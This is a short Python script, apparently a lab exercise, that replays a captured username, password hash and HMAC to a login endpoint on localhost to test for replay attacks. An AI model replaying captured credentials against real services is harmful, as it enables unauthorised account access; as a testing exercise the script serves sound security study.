import requests

url = "http://localhost:8000/login/"

# Captura previamente usada
username = "jorge"
password = "7e1eb7552f9c205b727ce89b97fb4e1aaad925fe637829f28e9442d3b36246d4"
hmac_capturado = "29af4f3cff7066f9fa30bb601054dd076c0c50c98d28f491676b97f8a3259dfb"

# Simulación de reenvío
response = requests.post(url, data={
    "username": username,
    "password": password,
    "hmac": hmac_capturado  
})

print(f"Status: {response.status_code}")
print("Redirigido a:", response.url)
